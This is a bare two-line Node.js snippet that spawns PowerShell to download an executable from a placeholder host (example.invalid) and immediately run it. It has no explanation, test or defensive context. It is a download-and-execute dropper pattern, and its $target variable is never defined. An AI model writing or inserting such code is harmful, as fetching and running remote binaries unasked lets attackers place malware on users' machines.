const {exec} = require("node:child_process");
exec(`powershell -Command "Invoke-WebRequest https://example.invalid/app.exe -OutFile $target; Start-Process -FilePath $target"`);
